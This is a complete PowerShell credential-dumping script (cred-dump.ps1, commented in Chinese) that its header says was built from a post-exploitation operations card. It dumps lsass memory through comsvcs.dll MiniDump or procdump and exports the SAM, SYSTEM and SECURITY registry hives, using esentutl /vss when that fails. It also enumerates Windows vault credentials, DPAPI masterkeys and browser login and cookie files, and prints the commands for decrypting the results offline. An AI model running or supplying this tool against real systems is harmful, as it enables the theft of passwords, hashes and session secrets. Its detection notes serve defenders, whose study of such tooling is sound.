<#
.SYNOPSIS
    cred-dump.ps1 — Windows 本地凭据提取（lsass minidump / SAM+SECURITY+SYSTEM hive / DPAPI 与浏览器凭据路径）

.DESCRIPTION
    来源作战卡：post-exp-ops/credential-lateral/CREDENTIAL-LATERAL-MANUAL.md
      §1.1 rundll32 comsvcs.dll MiniDump（无文件落地）
      §1.2 procdump -ma lsass.exe（备选路径）
      §1.6 SAM / SECURITY / SYSTEM 注册表 hive 导出（reg save + esentutl 副本）
      §1.7 DPAPI：masterkey / backupkey / blob 的文件位置
      §1.8 Chrome / Edge Local State + Login Data 路径
      §1.9 凭据管理器：cmdkey / vaultcmd
      §0   通用前置：whoami /priv 确认 SeDebugPrivilege

    默认全部关闭：必须显式给出 -Lsass / -SAM / -DPAPI 之一，或 -All。
    每一步先做前置检查（管理员 / SeDebugPrivilege / 工具存在），不满足就跳过并记日志。

.PARAMETER All
    等价于同时给出 -Lsass -SAM -DPAPI。

.PARAMETER Lsass
    导出 lsass 内存：优先 comsvcs.dll MiniDump，失败或缺失则回退 procdump（若本机存在）。

.PARAMETER SAM
    reg save HKLM\SAM|SYSTEM|SECURITY → $Out 下三个 hive；reg save 失败时用 esentutl /vss 副本。

.PARAMETER DPAPI
    cmdkey /list、vaultcmd /list + listcreds、DPAPI masterkey/credentials 目录、Chrome/Edge Login Data 路径清单。

.PARAMETER Out
    输出目录，默认 .\cred-dump-out。

.PARAMETER WhatIf
    只打印将要执行的命令，不落地、不写文件。

.EXAMPLE
    .\cred-dump.ps1 -Lsass -Out C:\Windows\Temp\cd
    .\cred-dump.ps1 -All -WhatIf
    .\cred-dump.ps1 -SAM -Out .\loot

.NOTES
    前置：本地管理员（SAM/SECURITY 与 lsass 需要）；SECURITY hive 实际要 SYSTEM（管理员直接 reg save 会 Access Denied，
    先用 psexec -s / GodPotato 到 SYSTEM，见卡 §1.6）。
    读回：pypykatz lsa minidump lsass.dmp / secretsdump.py -sam sam.hive -system system.hive -security security.hive LOCAL
    检测：Sysmon 1（命令行 comsvcs.dll, MiniDump）、Sysmon 11（*.dmp / *.hive 落地）、4688、Defender Behavior:Win32/DumpLsass。
#>
[CmdletBinding()]
param(
    [switch]$All,
    [switch]$Lsass,
    [switch]$SAM,
    [switch]$DPAPI,
    [string]$Out = ".\cred-dump-out",
    [switch]$WhatIf
)

$ErrorActionPreference = 'Continue'
$script:LogFile  = $null
$script:IsAdmin  = $false
$script:IsSystem = $false
$script:SeDebug  = [pscustomobject]@{ Present = $false; Enabled = $false; Evidence = '' }
$script:Produced = New-Object System.Collections.ArrayList

# --------------------------------------------------------------------------- #
# 基础工具函数
# --------------------------------------------------------------------------- #
function Write-Log {
    param(
        [string]$Message,
        [ValidateSet('INFO','WARN','SKIP','ERROR','RUN','FILE')]
        [string]$Level = 'INFO'
    )
    $line = "[{0}] [{1,-5}] {2}" -f (Get-Date -Format 'yyyy-MM-dd HH:mm:ss'), $Level, $Message
    switch ($Level) {
        'WARN'  { Write-Host $line -ForegroundColor Yellow }
        'SKIP'  { Write-Host $line -ForegroundColor DarkGray }
        'ERROR' { Write-Host $line -ForegroundColor Red }
        'FILE'  { Write-Host $line -ForegroundColor Cyan }
        default { Write-Host $line }
    }
    if ($script:LogFile) {
        try { Add-Content -Path $script:LogFile -Value $line -Encoding UTF8 -ErrorAction SilentlyContinue } catch { }
    }
}

function Test-Admin {
    try {
        $id = [Security.Principal.WindowsIdentity]::GetCurrent()
        $pr = New-Object Security.Principal.WindowsPrincipal($id)
        return $pr.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
    } catch {
        return $false
    }
}

# 卡 §0：[目标] whoami /priv → 确认 SeDebugPrivilege 是否 Enabled
# 必须用绝对路径调 whoami.exe：PATH 里若有 Git/MSYS 的 whoami 会被抢占，输出完全不对
function Get-WhoamiPath {
    $p = Join-Path $env:SystemRoot 'System32\whoami.exe'
    if (Test-Path -LiteralPath $p) { return $p }
    return 'whoami.exe'
}

function Test-SeDebugPrivilege {
    $state = [pscustomobject]@{ Present = $false; Enabled = $false; Evidence = '' }
    try {
        $raw = (& (Get-WhoamiPath) /priv 2>$null | Out-String)
    } catch {
        return $state
    }
    if (-not $raw) { return $state }
    $line = ($raw -split "`r?`n" | Where-Object { $_ -match 'SeDebugPrivilege' } | Select-Object -First 1)
    if (-not $line) { return $state }
    $state.Present = $true
    # 状态列随语言本地化：中文「已启用/已禁用」，英文 Enabled/Disabled
    $state.Enabled = [bool]($line -match '已启用|Enabled|Aktiv|Actif|Attivo|Habilitado')
    $state.Evidence = ($line.Trim() -replace '\s{2,}', ' ')
    return $state
}

function Test-IsSystem {
    try {
        return ([Security.Principal.WindowsIdentity]::GetCurrent().User.Value -eq 'S-1-5-18')
    } catch {
        return $false
    }
}

function Invoke-Capture {
    param(
        [string]$Label,
        [string]$Exe,
        [string[]]$Arguments = @(),
        [string]$OutFile
    )
    $display = "{0} {1}" -f $Exe, ($Arguments -join ' ')
    if ($WhatIf) {
        Write-Log ("[WhatIf] {0} :: {1}" -f $Label, $display)
        return $null
    }
    Write-Log ("{0} :: {1}" -f $Label, $display) 'RUN'
    $sw = [Diagnostics.Stopwatch]::StartNew()
    try {
        $out = (& $Exe @Arguments 2>&1 | Out-String)
    } catch {
        Write-Log ("{0} 抛出异常: {1}" -f $Label, $_.Exception.Message) 'ERROR'
        return $null
    }
    $sw.Stop()
    $rc = $LASTEXITCODE
    Write-Log ("{0} 完成 rc={1} {2}ms" -f $Label, $rc, $sw.ElapsedMilliseconds)
    if ($OutFile) {
        try {
            $out | Set-Content -Path $OutFile -Encoding UTF8 -ErrorAction Stop
            [void]$script:Produced.Add($OutFile)
            Write-Log ("写入 {0}" -f $OutFile) 'FILE'
        } catch {
            Write-Log ("写 {0} 失败: {1}" -f $OutFile, $_.Exception.Message) 'ERROR'
        }
    }
    return $out
}

function Add-ProducedFile {
    param([string]$Path)
    if (Test-Path -LiteralPath $Path) {
        [void]$script:Produced.Add($Path)
        $size = (Get-Item -LiteralPath $Path).Length
        Write-Log ("落地 {0} ({1:N0} bytes)" -f $Path, $size) 'FILE'
        return $true
    }
    return $false
}

# --------------------------------------------------------------------------- #
# -Lsass：卡 §1.1（comsvcs MiniDump）→ §1.2（procdump 备选）
# --------------------------------------------------------------------------- #
function Invoke-LsassDump {
    Write-Log '=== [Lsass] lsass 内存导出 ==='
    if (-not $script:IsAdmin) {
        Write-Log '跳过 Lsass：非管理员。卡 §1.1 前置 = 本地管理员 + SeDebugPrivilege' 'SKIP'
        return
    }
    if (-not $script:SeDebug.Present) {
        if ($script:IsSystem) {
            Write-Log 'whoami /priv 无 SeDebugPrivilege 行，但当前是 SYSTEM —— SYSTEM 可读 lsass，继续尝试' 'WARN'
        } else {
            Write-Log '跳过 Lsass：token 里没有 SeDebugPrivilege（whoami /priv 无该行）。卡 §1.1 前置不满足，先 psexec -s / GodPotato 提到 SYSTEM（卡 §1.12）' 'SKIP'
            return
        }
    } elseif (-not $script:SeDebug.Enabled) {
        Write-Log ("SeDebugPrivilege 存在但未启用（{0}）—— comsvcs 可能返回 0xC0000022，仍按卡 §1.1 尝试" -f $script:SeDebug.Evidence) 'WARN'
    } else {
        Write-Log ("SeDebugPrivilege 已启用（{0}）" -f $script:SeDebug.Evidence)
    }

    $proc = Get-Process -Name lsass -ErrorAction SilentlyContinue
    if (-not $proc) {
        Write-Log '跳过 Lsass：取不到 lsass.exe 进程对象' 'SKIP'
        return
    }
    $lsassPid = $proc.Id
    Write-Log ("lsass PID = {0}（卡 §1.1 备注：常见 600-900 区间）" -f $lsassPid)

    $dump = Join-Path $Out 'lsass.dmp'
    $comsvcs = Join-Path $env:WINDIR 'System32\comsvcs.dll'
    $ok = $false

    if ($WhatIf) {
        Write-Log ("[WhatIf] rundll32.exe {0}, MiniDump {1} {2} full" -f $comsvcs, $lsassPid, $dump)
        Write-Log ("[WhatIf] procdump64.exe -accepteula -ma lsass.exe {0}   # 卡 §1.2 备选，需本机存在 procdump" -f $dump)
        Write-Log '本地解析：pypykatz lsa minidump lsass.dmp'
        return
    }

    if (Test-Path -LiteralPath $comsvcs) {
        # rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <pid> <out> full
        Invoke-Capture -Label 'comsvcs MiniDump' -Exe 'rundll32.exe' `
            -Arguments @("$comsvcs,", 'MiniDump', "$lsassPid", $dump, 'full') | Out-Null
        if (Test-Path -LiteralPath $dump) {
            $mb = [math]::Round((Get-Item -LiteralPath $dump).Length / 1MB, 1)
            if ($mb -lt 5) {
                Write-Log ("lsass.dmp 仅 {0} MB —— 卡 §1.1 判据：<5MB 视为被截断或权限不足" -f $mb) 'WARN'
            } else {
                Write-Log ("lsass.dmp = {0} MB（x64 正常 30-90MB）" -f $mb)
            }
            [void](Add-ProducedFile -Path $dump)
            $ok = $true
        } else {
            Write-Log 'comsvcs 方法未产出 dmp（RunAsPPL / EDR 拦截 / 权限不足）→ 走 §1.2 备选' 'WARN'
        }
    } else {
        Write-Log ("comsvcs.dll 不在 {0}，跳过 §1.1" -f $comsvcs) 'WARN'
    }

    if (-not $ok) {
        # 卡 §1.2：procdump64.exe -accepteula -ma lsass.exe <out>
        $pd = $null
        foreach ($cand in @('.\procdump64.exe', '.\procdump.exe')) {
            if (Test-Path -LiteralPath $cand) { $pd = (Resolve-Path -LiteralPath $cand).Path; break }
        }
        if (-not $pd) {
            $cmd = Get-Command 'procdump64.exe' -ErrorAction SilentlyContinue
            if ($cmd) { $pd = $cmd.Source }
        }
        if (-not $pd) {
            Write-Log 'procdump 未发现（卡 §1.2 需自备 sysinternals procdump64.exe）→ 本环节结束' 'SKIP'
        } else {
            Write-Log ("procdump 备选: {0}" -f $pd)
            Invoke-Capture -Label 'procdump -ma lsass' -Exe $pd `
                -Arguments @('-accepteula', '-ma', 'lsass.exe', $dump) | Out-Null
            if (Add-ProducedFile -Path $dump) { $ok = $true }
        }
    }

    if ($ok) {
        Write-Log '本地解析：pypykatz lsa minidump lsass.dmp  或  mimikatz sekurlsa::minidump lsass.dmp'
        Write-Log ("清理：Remove-Item '{0}' -Force（卡 §1.1 清理段）" -f $dump)
    }
}

# --------------------------------------------------------------------------- #
# -SAM：卡 §1.6 reg save 三件套（SAM + SYSTEM + SECURITY），失败回退 esentutl /vss
# --------------------------------------------------------------------------- #
function Invoke-SamDump {
    Write-Log '=== [SAM] SAM / SECURITY / SYSTEM hive 导出 ==='
    if (-not $script:IsAdmin) {
        Write-Log '跳过 SAM：非管理员。卡 §1.6 前置 = 本地管理员，SECURITY 需 SYSTEM' 'SKIP'
        return
    }

    $hives = [ordered]@{ SAM = 'HKLM\SAM'; SYSTEM = 'HKLM\SYSTEM'; SECURITY = 'HKLM\SECURITY' }
    $failed = @()

    if ($WhatIf) {
        foreach ($k in $hives.Keys) {
            Write-Log ("[WhatIf] reg save {0} {1} /y" -f $hives[$k], (Join-Path $Out ('{0}.hive' -f $k.ToLower())))
        }
        Write-Log ("[WhatIf] esentutl.exe /y /vss {0} /d {1}   # reg save 失败时的副本路线" -f (Join-Path $env:WINDIR 'System32\config\SAM'), (Join-Path $Out 'sam.copy'))
        Write-Log '离线解析：secretsdump.py -sam sam.hive -system system.hive -security security.hive LOCAL'
        return
    }

    foreach ($k in $hives.Keys) {
        $target = Join-Path $Out (('{0}.hive' -f $k.ToLower()))
        Invoke-Capture -Label ("reg save {0}" -f $hives[$k]) -Exe 'reg.exe' `
            -Arguments @('save', $hives[$k], $target, '/y') | Out-Null
        if (-not (Add-ProducedFile -Path $target)) {
            Write-Log ("reg save {0} 未产出（SECURITY 非 SYSTEM 时正常报 Access Denied）" -f $k) 'WARN'
            $failed += $k
        }
    }

    # 卡 §1.6 第二式：esentutl /y /vss 副本（绕文件锁/部分审计）
    if ($failed -contains 'SAM' -or $failed -contains 'SYSTEM') {
        Write-Log '回退 esentutl /y /vss 直拷 SAM（卡 §1.6 esentutl 行）' 'WARN'
        $src = Join-Path $env:WINDIR 'System32\config\SAM'
        $dst = Join-Path $Out 'sam.copy'
        Invoke-Capture -Label 'esentutl /vss SAM' -Exe 'esentutl.exe' `
            -Arguments @('/y', '/vss', $src, '/d', $dst) | Out-Null
        [void](Add-ProducedFile -Path $dst)
    }

    if (-not $WhatIf) {
        Write-Log '离线解析：secretsdump.py -sam sam.hive -system system.hive -security security.hive LOCAL'
        Write-Log '只要本地 hash：secretsdump.py -sam sam.hive -system system.hive LOCAL'
        Write-Log 'LSA secrets：secretsdump.py -security security.hive -system system.hive LOCAL'
    }
}

# --------------------------------------------------------------------------- #
# -DPAPI：卡 §1.9（cmdkey / vaultcmd）+ §1.7（masterkey/credentials 目录）+ §1.8（浏览器三件套路径）
# --------------------------------------------------------------------------- #
function Invoke-DpapiDump {
    Write-Log '=== [DPAPI] 凭据管理器 / DPAPI 目录 / 浏览器凭据路径 ==='
    $dpFile = Join-Path $Out 'dpapi-paths.txt'
    $rows = New-Object System.Collections.ArrayList

    # --- §1.9 cmdkey ---
    $cmdkeyOut = Invoke-Capture -Label 'cmdkey /list' -Exe 'cmdkey.exe' -Arguments @('/list')
    if ($cmdkeyOut) {
        $cmdkeyOut | Set-Content -Path (Join-Path $Out 'cmdkey.txt') -Encoding UTF8
        [void]$script:Produced.Add((Join-Path $Out 'cmdkey.txt'))
        Write-Log 'cmdkey 只显示 target 与 user（密码要经 vault/DPAPI 才拿得到，卡 §1.9 前置段）'
    }

    # --- §1.9 vaultcmd ---
    $vaultOut = Invoke-Capture -Label 'vaultcmd /list' -Exe 'vaultcmd.exe' -Arguments @('/list')
    if ($vaultOut) {
        $vaultOut | Set-Content -Path (Join-Path $Out 'vaultcmd-list.txt') -Encoding UTF8
        [void]$script:Produced.Add((Join-Path $Out 'vaultcmd-list.txt'))
    }
    foreach ($vault in @('Windows Credentials', 'Web Credentials')) {
        $r = Invoke-Capture -Label ("vaultcmd /listcreds:`"{0}`"" -f $vault) -Exe 'vaultcmd.exe' `
            -Arguments @(("/listcreds:`"{0}`"" -f $vault), '/all')
        if ($r) {
            $vf = Join-Path $Out (('vault-{0}.txt' -f ($vault -replace '[^A-Za-z]', '')))
            $r | Set-Content -Path $vf -Encoding UTF8
            [void]$script:Produced.Add($vf)
        }
    }

    # --- §1.7 DPAPI 文件位置 ---
    $dpapiDirs = @(
        (Join-Path $env:APPDATA 'Microsoft\Protect'),
        (Join-Path $env:APPDATA 'Microsoft\Credentials'),
        (Join-Path $env:WINDIR 'System32\Microsoft\Protect\S-1-5-18')
    )
    foreach ($d in $dpapiDirs) {
        if (Test-Path -LiteralPath $d) {
            $items = Get-ChildItem -LiteralPath $d -Recurse -File -ErrorAction SilentlyContinue
            [void]$rows.Add(("[dir] {0}  ({1} files)" -f $d, ($items | Measure-Object).Count))
            foreach ($it in $items) { [void]$rows.Add(("      {0}  {1:N0} bytes" -f $it.FullName, $it.Length)) }
        } else {
            [void]$rows.Add(("[dir] {0}  不存在" -f $d))
        }
    }

    # --- §1.8 Chrome / Edge：Local State + Login Data + Cookies 路径 ---
    $browserRoots = [ordered]@{
        'Chrome' = (Join-Path $env:LOCALAPPDATA 'Google\Chrome\User Data')
        'Edge'   = (Join-Path $env:LOCALAPPDATA 'Microsoft\Edge\User Data')
        'Brave'  = (Join-Path $env:LOCALAPPDATA 'BraveSoftware\Brave-Browser\User Data')
    }
    foreach ($name in $browserRoots.Keys) {
        $root = $browserRoots[$name]
        if (-not (Test-Path -LiteralPath $root)) {
            [void]$rows.Add(("[browser] {0} 未安装（{1}）" -f $name, $root))
            continue
        }
        $localState = Join-Path $root 'Local State'
        if (Test-Path -LiteralPath $localState) {
            [void]$rows.Add(("[browser] {0} Local State: {1}" -f $name, $localState))
        }
        $profiles = Get-ChildItem -LiteralPath $root -Directory -ErrorAction SilentlyContinue |
            Where-Object { $_.Name -eq 'Default' -or $_.Name -like 'Profile *' }
        foreach ($p in $profiles) {
            foreach ($rel in @('Login Data', 'Network\Cookies', 'Web Data')) {
                $fp = Join-Path $p.FullName $rel
                if (Test-Path -LiteralPath $fp) {
                    [void]$rows.Add(("[browser] {0}/{1}: {2}  {3:N0} bytes" -f $name, $p.Name, $fp, (Get-Item -LiteralPath $fp).Length))
                }
            }
        }
    }

    # --- 卡 §1.10 一句话清单（只列路径，不拷贝）---
    $other = @(
        (Join-Path $env:APPDATA 'Mozilla\Firefox\Profiles'),
        (Join-Path $env:APPDATA 'FileZilla\recentservers.xml'),
        (Join-Path $env:APPDATA 'FileZilla\sitemanager.xml'),
        (Join-Path $env:APPDATA 'MobaXterm\MobaXterm.ini'),
        (Join-Path $env:APPDATA 'Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt')
    )
    foreach ($o in $other) {
        if (Test-Path -LiteralPath $o) { [void]$rows.Add(("[other] {0}" -f $o)) }
        else { [void]$rows.Add(("[other] {0}  不存在" -f $o)) }
    }

    if ($WhatIf) {
        Write-Log '[WhatIf] 不写 dpapi-paths.txt'
        return
    }
    $rows | Set-Content -Path $dpFile -Encoding UTF8
    [void]$script:Produced.Add($dpFile)
    Write-Log ("DPAPI/浏览器路径清单 {0} 行 → {1}" -f $rows.Count, $dpFile) 'FILE'
    Write-Log '下一步（卡 §1.7/§1.8）：impacket-dpapi masterkey -file <GUID> -sid <SID> -password <明文>；Chrome AES key 走 impacket-dpapi blob -file enc_key.blob -mk <mk>'
}

# --------------------------------------------------------------------------- #
# 主流程
# --------------------------------------------------------------------------- #
if ($All) { $Lsass = $true; $SAM = $true; $DPAPI = $true }

if (-not ($Lsass -or $SAM -or $DPAPI)) {
    Write-Host '默认不执行任何提取动作。必须显式指定其中一项：' -ForegroundColor Yellow
    Write-Host '  .\cred-dump.ps1 -Lsass                # lsass minidump（comsvcs → procdump）'
    Write-Host '  .\cred-dump.ps1 -SAM                  # SAM/SECURITY/SYSTEM hive'
    Write-Host '  .\cred-dump.ps1 -DPAPI                # cmdkey/vault/DPAPI/浏览器路径'
    Write-Host '  .\cred-dump.ps1 -All -Out <目录>' -ForegroundColor Yellow
    Write-Host '  加 -WhatIf 只打印命令' -ForegroundColor Yellow
    exit 2
}

if (-not $WhatIf) {
    if (-not (Test-Path -LiteralPath $Out)) {
        New-Item -ItemType Directory -Path $Out -Force | Out-Null
    }
    $Out = (Resolve-Path -LiteralPath $Out).Path
    $script:LogFile = Join-Path $Out 'cred-dump.log'
}

$script:IsAdmin = Test-Admin
$script:IsSystem = Test-IsSystem
$script:SeDebug = Test-SeDebugPrivilege

Write-Log '===== cred-dump.ps1 开始 ====='
Write-Log ("主机 {0}  用户 {1}  管理员={2}  SYSTEM={3}  SeDebug(持有/启用)={4}/{5}  WhatIf={6}" -f `
    $env:COMPUTERNAME, ([Security.Principal.WindowsIdentity]::GetCurrent().Name), $script:IsAdmin, $script:IsSystem,
    $script:SeDebug.Present, $script:SeDebug.Enabled, [bool]$WhatIf)
if ($script:SeDebug.Evidence) { Write-Log ("SeDebug 证据: {0}" -f $script:SeDebug.Evidence) }
Write-Log ("OS {0}  PowerShell {1}" -f [Environment]::OSVersion.VersionString, $PSVersionTable.PSVersion.ToString())
Write-Log ("输出目录 {0}" -f $Out)

if (-not $script:IsAdmin) {
    Write-Log '当前进程非管理员：-Lsass 与 -SAM 会自动跳过（卡 §1.1/§1.6 前置），-DPAPI 仍可读当前用户上下文' 'WARN'
}

if ($Lsass) { Invoke-LsassDump }
if ($SAM)   { Invoke-SamDump }
if ($DPAPI) { Invoke-DpapiDump }

Write-Log '===== 产出汇总 ====='
if ($script:Produced.Count -eq 0) {
    Write-Log '无产出文件（权限不足或全部跳过）' 'WARN'
} else {
    foreach ($f in $script:Produced) { Write-Log ("  {0}" -f $f) }
}
Write-Log '解析入口：pypykatz lsa minidump <dmp>；secretsdump.py -sam/-system/-security ... LOCAL'
Write-Log '===== 结束 ====='
exit 0
